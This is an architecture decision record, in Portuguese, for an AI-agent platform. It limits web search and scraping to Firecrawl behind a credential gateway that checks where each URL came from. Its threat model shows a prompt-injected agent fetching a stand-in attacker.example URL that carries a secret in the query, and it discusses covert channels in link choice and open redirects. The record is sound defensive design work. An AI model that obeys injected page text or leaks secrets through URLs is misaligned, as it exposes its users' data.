[English](../../en/adr/ADR-0011-web-research-provenance.md) | [Português](ADR-0011-web-research-provenance.md)

# ADR-0011: Pesquisa Web via Firecrawl com Proveniência de URL

> **Nota (V2):** os nós agora se chamam `bright` (VPS 1, antes "Hub") e `handover` (VPS 2, antes "Spoke" ou "nó de produtos"). Este registro mantém os nomes da época.

- **Status:** Aceito
- **Escopo:** `hub/credential-gateway/routes.yaml` (rota `firecrawl`), `internal/credgateway/{config.go,gateway.go,provenance.go}`, `hub/compose.yaml` (alias `aitown-firecrawl`), `internal/secrets/gateway.go`, `internal/security/hubchecks.go` (`sec-hub-hermes-credential-boundary`), `hub/images/hermes/lock.sh`, o bloco `web:` de todo perfil da factory
- **Baseia-se em:** [ADR-0010](ADR-0010-credential-gateway-hermes-egress.md)

## Contexto

O Lead e os workers precisam da web para achar documentação, artigos e changelogs. Depois da ADR-0010, a única ferramenta web que restou foi uma busca que só envia consultas (`ddgs`) pelo proxy de egress do Hermes. Ela devolvia links mas não lia páginas, então os agentes trabalhavam só com os trechos da busca.

Ler páginas tem dois riscos distintos:

1. **Tocar sites hostis.** Se o próprio Hermes baixasse as páginas, todo site que um agente abrisse chegaria ao Hub, e a allowlist do proxy precisaria de curingas.
2. **Exfiltração por URL.** Um agente que sofreu prompt injection pode ser instruído a ler `https://attacker.example/?d=<segredo>`. Seja quem for que busque a página, a própria requisição entrega o dado. Um leitor hospedado como o Firecrawl elimina o risco 1, mas não o risco 2. Nem um leitor hospedado nem o servidor MCP dele impedem a injeção em si: o conteúdo da página continua sendo texto não confiável no contexto.

O Hermes tem um backend nativo do Firecrawl para `web_search` e `web_extract` (o SDK `firecrawl-py`). A alternativa via MCP só acrescentaria outro processo com o mesmo alcance.

## Decisão

1. **O Firecrawl é o único backend web, atrás do gateway de credenciais.** Todo perfil define `web.backend`, `web.search_backend` e `web.extract_backend` como `firecrawl`, e `web.keyless_fallback: false`. Um backend explícito desliga o fallback gerenciado do Hermes, e `keyless_fallback: false` desliga o anel de busca sem chave; os dois contornariam o gateway. O extra `firecrawl` é travado por hash na imagem, e o extra `ddgs` e os buscadores dele saem da imagem e da allowlist do Hermes. O Hermes tem o placeholder `FIRECRAWL_API_KEY=aitown-credential-gateway` e `FIRECRAWL_API_URL=http://aitown-firecrawl:8080`. A chave real fica só no gateway (perfil SOPS `hub-credential-gateway`).
2. **Roteamento por alias de host.** O `firecrawl-py` descarta o caminho de `FIRECRAWL_API_URL` e chama `<host>/v2/...`, então o prefixo `/<rota>/` de sempre não funciona. Uma rota pode listar `hosts`: na `aitown-hermes-net` o gateway também responde como `aitown-firecrawl`, e uma requisição com esse `Host` é atendida pela rota `firecrawl` no caminho raiz. Os aliases são nomes em minúsculas, únicos entre as rotas, e o Hermes inclui o alias no `NO_PROXY`.
3. **A rota fica restrita a duas operações.** `paths: [/v2/search, /v2/scrape]` permite só essas; crawl, map, batch, extract, agent e todo endpoint `v1` respondem `404`. As requisições precisam ser `POST` com um único objeto JSON, sem query string e sem `Content-Encoding`. `request_fields` lista os campos de primeiro nível que cada caminho aceita. A lista do scrape exclui `actions` (que executa JavaScript), `headers`, `webhook`, `jsonOptions` e as opções de crawl. A lista da busca exclui `scrapeOptions`, então os resultados de busca não trazem conteúdo de página. Qualquer outro campo responde `400`.
4. **Proveniência de URL.** Um scrape só é encaminhado se toda URL estiver aprovada:
   - **Resultados de busca.** Depois de um `200` de `/v2/search`, o gateway registra os itens de `data.web[]`, `data.news[]` e `data.images[]` (`result_arrays`): o `url` de um item objeto, ou o próprio item quando é string. Títulos, descrições e qualquer outro array nunca aprovam nada. Uma URL registrada é aprovada com a mesma query string canônica, ou sem nenhuma. A canonicalização remove o fragmento, a porta padrão, a barra final e a caixa do host, e ordena os parâmetros da query.
   - **Hosts de documentação confiáveis.** Uma URL sem query num host exato de `trusted_hosts` (`docs.python.org`, `pkg.go.dev`, `kubernetes.io`, ...) é aprovada sem busca. Curingas e IPs são rejeitados.
   - **Nada mais.** Links encontrados dentro de uma página lida não são aprovados, porque uma página com muitas URLs do atacante transformaria a escolha do link pelo agente num canal oculto.

   Um scrape negado nunca chega ao Firecrawl. Ele responde `403` com um erro JSON no formato do Firecrawl, que orienta o agente a ler páginas devolvidas pelo `web_search` ou páginas de documentação confiáveis. A linha de auditoria registra `provenance denied: <host>` sem o caminho nem a query. O registro de aprovações fica em memória, é limitado (`max_urls`, os mais antigos saem primeiro), expira após `ttl_hours` e é por rota.
5. **A auditoria garante isso.** `sec-hub-hermes-credential-boundary` falha quando uma rota para um upstream capaz de buscar páginas (`api.firecrawl.dev`) não tem proveniência, quando algum caminho dela aceita um campo perigoso, ou quando a allowlist do Hermes contém o host upstream de alguma rota (o que permitiria uma chamada direta que pula o gateway). Cada caso tem um teste de mutação.

## Consequências

- **Positivas:**
  - Os agentes conseguem buscar e ler páginas. O Hub nunca se conecta aos sites que lê.
  - A chave do Firecrawl fica fora do Hermes.
  - Um agente injetado não consegue mais enviar dados para fora por uma URL escolhida: só lê o que uma busca devolveu, ou um conjunto fixo de páginas de documentação.
  - A allowlist do Hermes perde os buscadores de que precisava antes.
- **Riscos residuais:**
  - **A consulta de busca já é uma mensagem de saída.** Ela chega ao Firecrawl e aos provedores de busca dele. Esse canal existe com qualquer backend de busca; um terceiro arbitrário não consegue lê-lo, mas os provedores veem a consulta.
  - **Escolher entre resultados vaza alguns bits.** Quais dos resultados registrados o agente lê fica visível para esses sites. Com no máximo algumas dezenas de resultados por busca, é um canal de baixa vazão.
  - **Hosts confiáveis podem ter open redirects no caminho.** A aprovação só sem query fecha a forma comum `?url=`; a lista se restringe a grandes sites de documentação e toda inclusão é uma mudança revisada.
  - **O conteúdo continua não confiável.** O texto da página pode carregar prompt injection. O guard de memória marca como contaminadas as sessões que chamam ferramentas `web_*` (ADR-0009), as skills mandam tratar conteúdo web como dado, e as ferramentas dos agentes continuam dentro das fronteiras de sandbox e de egress.
  - **As aprovações se perdem quando o gateway reinicia.** O agente busca de novo.
  - **Deriva do SDK.** Um campo novo que o `firecrawl-py` passe a enviar, ou um novo formato de resposta, é recusado (`400 request field ... not allowed`) ou não é registrado (`recorded 0 result urls`) até o `routes.yaml` ser atualizado. A falha é fechada e aparece no log do gateway.
  - **O padrão `skipTlsVerification: true` do Firecrawl** vale para a busca da página feita pelo próprio Firecrawl, não para o Hub.
- **Custo:** créditos do Firecrawl a cada busca e scrape. Não existe fallback gratuito, por decisão: o nível sem chave do Firecrawl recusou nosso IP de egress durante os testes.
- **Verificado localmente:**
  - Testes unitários cobrem os casos de negação, aprovação, query, campos, alias, expiração, remoção por limite e configuração.
  - Uma stack compose com as imagens reais e o `routes.yaml` real executou as ferramentas `web_search` e `web_extract` do próprio Hermes. Com uma chave deliberadamente inválida:
    - a busca chegou ao Firecrawl pelo alias com injeção (`401 Invalid token`);
    - um scrape de `attacker.example` foi recusado pelo gateway com a mensagem de proveniência e nunca saiu do Hub;
    - um scrape de uma página de `docs.python.org` chegou ao Firecrawl (`401`);
    - uma chamada direta do Hermes para `api.firecrawl.dev` foi recusada pelo proxy de egress.
- **Não verificado aqui:** busca e scrape com uma chave válida (o caminho de aprovação busca → scrape contra a resposta real do Firecrawl), que é conferido na homologação.
